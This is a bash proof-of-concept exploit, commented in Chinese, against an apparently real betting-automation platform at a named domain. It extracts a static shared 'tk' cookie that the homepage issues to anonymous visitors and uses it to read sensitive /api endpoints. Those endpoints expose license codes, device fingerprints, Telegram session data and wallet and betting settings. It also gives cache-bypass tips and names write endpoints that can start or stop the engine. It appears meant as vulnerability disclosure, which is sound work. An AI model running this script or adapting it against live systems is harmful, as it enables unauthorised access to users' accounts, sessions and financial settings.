#!/usr/bin/env bash
# Zenith 飞投平台 — 首页下发全站共享静态令牌 tk → 全量 /api/* 未授权访问（POC）
# 原理：平台把唯一 API 访问令牌作为 cookie tk 随首页响应下发给任意匿名访客；
#       该值全站共享且静态不变（两次独立 GET / 下发同一值，非会话绑定），
#       后端全部 /api/* 仅校验该 cookie，因此匿名访客无需登录即等价平台级 API 身份。
#       cookie 无 HttpOnly/Secure，亦可被 XSS/中间人直接窃取。
# 用法：TARGET=https://jnd28.online bash zenith_static_tk_unauth.sh

TARGET="${1:-https://jnd28.online}"

echo "== [1] 取令牌：访问首页，从 Set-Cookie 现场提取 tk（不要硬编码旧值，令牌可能轮换）"
HEADERS=$(curl -sk --noproxy '*' -D - -o /dev/null "$TARGET/")
echo "$HEADERS" | grep -i '^set-cookie'
# 预期：Set-Cookie: tk=<16位静态值>; Path=/; SameSite=Lax   ← 注意：无 HttpOnly / 无 Secure
TK=$(echo "$HEADERS" | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)
[ -z "$TK" ] && { echo "[!] 未取到 tk：检查是否被 CDN/反代剥离 Set-Cookie（加随机 query 穿缓存重试）"; exit 1; }
echo "[+] tk 已现场提取（不回显明文）"

echo "== [2] 阴性对照：不带令牌应被拒"
curl -sk --noproxy '*' "$TARGET/api/ping"; echo
# 预期：HTTP 401  {"error": "unauthorized"}

echo "== [3] 阳性：仅带首页下发的 tk（不登录任何用户）读敏感接口"
for P in license/state overview settings algos; do
  echo "--- GET /api/$P"
  curl -sk --noproxy '*' -H "Cookie: tk=$TK" "$TARGET/api/$P" | head -c 500; echo
done
# 预期：均 HTTP 200，body 以 {"ok": true, ...} 开头：
#   /api/license/state → 产品授权码(plan/days_left/code) + 设备指纹(device)
#   /api/overview      → 引擎运行态(mode/enabled/state.status) + TG 绑定(手机号后四位/api_id/session) + 策略金额
#   /api/settings      → 完整投注/风控/钱包配置(单注金额 per_bet、钱包机器人 wallet.bot、mode=live)
#   /api/algos         → 策略列表

echo "== [4] 判据（三条同时成立才判定）"
echo "  a) 首页 Set-Cookie 下发 tk 且两次独立访问值不变 → 静态共享令牌而非会话令牌"
echo "  b) 无 cookie 401 / 带 tk 200 的阴阳对照成立 → 该 cookie 即唯一鉴权门槛"
echo "  c) /api/license/state、/api/settings、/api/overview 等敏感接口可读 → 未授权访问成立"

echo "== [!] 失败常见原因"
echo "  - 硬编码旧 tk 已轮换 → 必须现场取首页 Set-Cookie"
echo "  - CDN 缓存剥离 Set-Cookie → -D - 看原始响应头，加随机 query 穿缓存"
echo "  - 浏览器测试时 cookie 自动携带，curl 必须手动 -H 'Cookie: tk=...'"
echo "  - 首页 JS 接口门户自述可凭令牌 POST /api/control 启停引擎、POST /api/settings 保存参数；"
echo "    写操作未在本轮验证，属高影响动作，勿在授权范围外盲打。"